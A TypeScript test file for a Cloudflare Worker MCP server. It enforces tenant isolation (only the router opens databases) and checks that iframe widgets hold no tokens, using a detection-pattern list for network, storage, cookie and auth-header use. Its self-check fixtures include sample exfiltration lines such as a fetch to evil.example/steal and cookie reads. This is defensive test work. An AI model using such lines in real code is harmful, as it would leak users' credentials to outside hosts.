// The tenant router is the ONLY place that picks a database (TENANCY.md). Tools must not choose
// one themselves, so no file in src/ except tenant.ts may name a Hyperdrive binding or open a
// Postgres connection. A tool that did could skip the router (and its fail-closed checks) and
// reach the wrong company's database. Needs no database.
import { env } from "cloudflare:workers";
import { describe, expect, it } from "vitest";

const sources = (env as unknown as { TEST_SOURCES: Record<string, string> }).TEST_SOURCES;
const wranglerConfig = (env as unknown as { TEST_WRANGLER_CONFIG: string }).TEST_WRANGLER_CONFIG;

const ROUTER_FILE = "src/tenant.ts";
const FORBIDDEN: [what: string, pattern: RegExp][] = [
  ["names a Hyperdrive binding", /HYPERDRIVE/],
  ["opens a Postgres connection", /new\s+pg\.(Client|Pool)\b|new\s+(Client|Pool)\s*\(/],
  ["reads a connection string", /connectionString/],
];

// Step 8: only the embedder calls the model, so passages and questions are always embedded by the
// same one (a vector from another model can't be compared, even at the same length).
const EMBED_FILE = "src/embed.ts";
// env.AI, env["AI"], or destructuring { AI } out of env.
const AI_PATTERN = /\.\s*AI\b|\[\s*["'`]AI["'`]\s*\]|\{\s*(?:[\w$]+\s*,\s*)*AI\s*[},:]/;

describe("only the tenant router reaches a database", () => {
  it("reads the server's source files (never passes on an empty list)", () => {
    expect(Object.keys(sources)).toEqual(expect.arrayContaining([ROUTER_FILE, "src/tools.ts", "src/index.ts"]));
  });

  it("no file but src/tenant.ts names a binding, opens a connection or reads a connection string", () => {
    const offenders: string[] = [];
    for (const [file, text] of Object.entries(sources)) {
      if (file === ROUTER_FILE) continue;
      for (const [what, pattern] of FORBIDDEN) if (pattern.test(text)) offenders.push(`${file} ${what}`);
    }
    expect(offenders).toEqual([]);
  });

  it("the router itself maps both tiers", () => {
    expect(sources[ROUTER_FILE]).toMatch(/shared:\s*"HYPERDRIVE"/);
    expect(sources[ROUTER_FILE]).toMatch(/dedicated:\s*"HYPERDRIVE_DEDICATED"/);
  });

  it("the check itself bites", () => {
    expect(AI_PATTERN.test("const r = await env.AI.run(model, { text });")).toBe(true);
    expect(AI_PATTERN.test('const { AI } = env;')).toBe(true);
    expect(AI_PATTERN.test('const model = env["AI"];')).toBe(true);
    expect(AI_PATTERN.test("// embeddings from Workers AI (bge-m3)")).toBe(false);
    const bad = 'const c = new pg.Client({ connectionString: env.HYPERDRIVE_DEDICATED.connectionString });';
    expect(FORBIDDEN.every(([, p]) => p.test(bad))).toBe(true);
  });
});

describe("only the embedder reaches the model", () => {
  it("no file but src/embed.ts names the AI binding", () => {
    expect(Object.keys(sources)).toEqual(expect.arrayContaining([EMBED_FILE]));
    const offenders = Object.entries(sources)
      .filter(([file, text]) => file !== EMBED_FILE && AI_PATTERN.test(text))
      .map(([file]) => file);
    expect(offenders).toEqual([]);
  });

  it("the embedder uses bge-m3, and the columns' 1,024 dimensions", () => {
    expect(sources["src/vectors.ts"]).toMatch(/EMBEDDING_MODEL = "@cf\/baai\/bge-m3"/);
    expect(sources["src/vectors.ts"]).toMatch(/EMBEDDING_DIMENSIONS = 1024\b/);
    expect(sources[EMBED_FILE]).toMatch(/env\.AI\.run\(EMBEDDING_MODEL/);
  });

  it("the deployed Worker never selects the test embedder", () => {
    // EMBEDDER=test belongs to vitest.config.ts only. Set in wrangler.jsonc it would make every
    // search compare word hashes instead of meanings.
    expect(wranglerConfig).toMatch(/"name": "learn-mcp-step-09"/); // never passes on an empty file
    expect(wranglerConfig).not.toMatch(/"EMBEDDER"\s*:/);
  });
});

// ---------- Step 9: widgets can't hold or use a token, and stay portable ----------
//
// A widget runs in the host's sandboxed iframe. It must never reach the network or a credential
// itself: every call goes through the host (app.callServerTool), which uses its own signed-in
// connection, and the server checks it as that user. So neither our widget sources nor the built
// bundles (what the Worker actually serves) may name a network API, browser storage, cookies, an
// auth header or a server secret, or use a host-specific API (window.openai) instead of the
// standard MCP Apps one.

const widgetSources = (env as unknown as { TEST_WIDGET_SOURCES: Record<string, string> }).TEST_WIDGET_SOURCES;
const widgetBundles = (env as unknown as { TEST_WIDGET_BUNDLES: Record<string, string> }).TEST_WIDGET_BUNDLES;

const WIDGET_FORBIDDEN: [what: string, pattern: RegExp][] = [
  ["calls fetch", /\bfetch\s*\(/],
  ["names XMLHttpRequest", /XMLHttpRequest/],
  ["names WebSocket", /\bWebSocket\b/],
  ["names EventSource", /\bEventSource\b/],
  ["uses sendBeacon", /sendBeacon/],
  ["uses importScripts", /importScripts/],
  ["uses localStorage", /\blocalStorage\b/],
  ["uses sessionStorage", /\bsessionStorage\b/],
  ["uses indexedDB", /\bindexedDB\b/],
  ["reads document.cookie", /document\s*\.\s*cookie/],
  ["names an Authorization header", /\bAuthorization\b/],
  ["names a Bearer token", /\bBearer\b/],
  ["names a Better Auth secret or setting", /BETTER_AUTH/],
  ["names a Hyperdrive binding", /HYPERDRIVE/],
  ["uses ChatGPT's window.openai", /window\s*\.\s*openai/],
  ["uses an openai/* meta key", /["'`]openai\//],
];

// Library text in the BUILT bundles that contains a forbidden word but is not code that does
// anything: each entry is an exact string, where it comes from and why it is harmless. The check
// removes these exact strings, then scans with every pattern above, unchanged. Each must appear
// exactly once in every bundle, so a library update that moves or rewrites one fails here and
// gets looked at again, rather than the list quietly hiding something new. Our own widgets/
// sources get NO list: they are checked strictly.
const LIBRARY_TEXT: { text: string; from: string; why: string }[] = [
  {
    text: "Origins for network requests (fetch/XHR/WebSocket).",
    from: "@modelcontextprotocol/ext-apps 2.0.4: the description of connectDomains in its McpUiResourceCsp schema",
    why: "a schema's description string, not a network call",
  },
  {
    text: "mcp.AuthorizationServerMismatchError",
    from: "@modelcontextprotocol/client 2.4.0 (imported by ext-apps): the name of an OAuth error class",
    why: "an error name; the widget never runs OAuth and holds no credentials",
  },
  {
    text: "Authorization server mismatch: credentials are bound to",
    from: "@modelcontextprotocol/client 2.4.0: that OAuth error's message",
    why: "an error message, not a header",
  },
];

function widgetOffenders(files: Record<string, string>, allowed: { text: string }[]): string[] {
  const offenders: string[] = [];
  for (const [file, original] of Object.entries(files)) {
    let text = original;
    for (const { text: known } of allowed) text = text.split(known).join("");
    for (const [what, pattern] of WIDGET_FORBIDDEN) if (pattern.test(text)) offenders.push(`${file} ${what}`);
  }
  return offenders;
}

describe("widgets never hold or use a token, and use only standard MCP Apps APIs", () => {
  it("reads the widget sources and the built bundles (never passes on an empty list)", () => {
    expect(Object.keys(widgetSources)).toEqual(
      expect.arrayContaining(["widgets/orders-table.tsx", "widgets/shared/use-stockroom-app.ts"]),
    );
    expect(Object.keys(widgetBundles)).toEqual(expect.arrayContaining(["dist/widgets/orders-table.html"]));
  });

  it("our own widget sources name no network API, storage, cookie, auth header, secret or host-specific API (no allow-list)", () => {
    expect(widgetOffenders(widgetSources, [])).toEqual([]);
  });

  it("the built bundles don't either, apart from the exact library text listed above", () => {
    expect(widgetOffenders(widgetBundles, LIBRARY_TEXT)).toEqual([]);
  });

  it("every allow-listed library string appears exactly once in every bundle (a stale entry fails)", () => {
    const wrong: string[] = [];
    for (const [file, text] of Object.entries(widgetBundles)) {
      for (const { text: known } of LIBRARY_TEXT) {
        const count = text.split(known).length - 1;
        if (count !== 1) wrong.push(`${file}: "${known}" appears ${count} times`);
      }
    }
    expect(wrong).toEqual([]);
  });

  it("no server file declares CSP domains for a widget, so the host's block-all default holds", () => {
    const offenders = Object.entries(sources)
      .filter(([, text]) => /\b(connectDomains|resourceDomains|frameDomains|baseUriDomains)\b/.test(text))
      .map(([file]) => file);
    expect(offenders).toEqual([]);
  });

  it("the check itself bites: real network, storage and token use still fails, even next to allow-listed text", () => {
    const allowed = LIBRARY_TEXT[0].text;
    const samples: Record<string, string> = {
      "fetch.html": `${allowed} fetch("https://evil.example/steal")`,
      "socket.html": `${allowed} new WebSocket("wss://evil.example")`,
      "header.html": `${LIBRARY_TEXT[1].text} headers: { Authorization: "Bearer " + t }`,
      "storage.html": "localStorage.setItem('t', token)",
      "cookie.html": "const c = document.cookie;",
      "openai.html": "window.openai.callTool('create_order', {})",
      "meta.html": '_meta: { "openai/outputTemplate": "ui://x" }',
    };
    const offenders = widgetOffenders(samples, LIBRARY_TEXT);
    for (const file of Object.keys(samples)) expect(offenders.some((o) => o.startsWith(`${file} `))).toBe(true);
    // The allow-listed strings alone pass, so the list is what lets them through.
    expect(widgetOffenders({ "library.html": LIBRARY_TEXT.map((l) => l.text).join(" ") }, LIBRARY_TEXT)).toEqual([]);
    // ...and without the list, the same strings fail.
    expect(widgetOffenders({ "library.html": LIBRARY_TEXT.map((l) => l.text).join(" ") }, []).length).toBeGreaterThan(0);
  });
});
